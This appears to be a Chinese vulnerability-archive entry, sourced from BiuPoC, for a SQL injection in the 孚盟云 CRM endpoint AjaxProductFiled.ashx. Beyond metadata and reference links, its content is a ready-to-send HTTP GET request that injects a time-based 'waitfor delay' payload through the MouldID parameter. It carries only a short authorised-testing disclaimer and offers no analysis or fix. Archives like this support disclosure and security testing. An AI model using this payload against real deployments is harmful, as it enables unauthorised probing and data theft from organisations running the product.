---
title: 孚盟云 AjaxProductFiled.ashx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云
published: '2025-09-22'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1970011291540131840
biupoc_url: https://poc.biu.life/ti/DIBPDzv1YilEwqPvCkN8Vyl1QVbc8UB0RzNNn44xpr_fyMkj9R6LKzae9OyLQ_x0J7zXNZJonGH8nw26Jk5xqDU_B14HMB4CHn0
references:
- https://mrxn.net/jswz/fumacrm-Dingding-AjaxProductFiled-sqli.html
- https://ddpoc.com/DVB-2026-10735.html
- https://ddpoc.com/DVB-2026-11060.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AD%9A%E7%9B%9F%E4%BA%91-AjaxMethod.ashx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://cn-sec.com/archives/2433968.html
- https://www.ddpoc.com/DVB-2024-6003.html
- https://mrxn.net/jswz/page/12
---

# 孚盟云 AjaxProductFiled.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DIBPDzv1YilEwqPvCkN8Vyl1QVbc8UB0RzNNn44xpr_fyMkj9R6LKzae9OyLQ_x0J7zXNZJonGH8nw26Jk5xqDU_B14HMB4CHn0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云
- **收录日期**：2025-09-22
- **PoC 状态**：Public

## 描述

孚盟云 AjaxProductFiled.ashx SQL注入漏洞

## PoC

```http
GET /m/Dingding/Ajax/AjaxProductFiled.ashx?method=savePuductFiled&MouldID=-1%27waitfor+delay%270:0:3%27-- HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.5672.93 Safari/537.36
```

独立文件：[`pocs/2025/2025_孚盟云-ajaxproductfiled-ashx-sql注入漏洞.http`](../../pocs/2025/2025_孚盟云-ajaxproductfiled-ashx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1970011291540131840
- https://mrxn.net/jswz/fumacrm-Dingding-AjaxProductFiled-sqli.html
- https://ddpoc.com/DVB-2026-10735.html
- https://ddpoc.com/DVB-2026-11060.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AD%9A%E7%9B%9F%E4%BA%91-AjaxMethod.ashx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://cn-sec.com/archives/2433968.html
- https://www.ddpoc.com/DVB-2024-6003.html
- https://mrxn.net/jswz/page/12
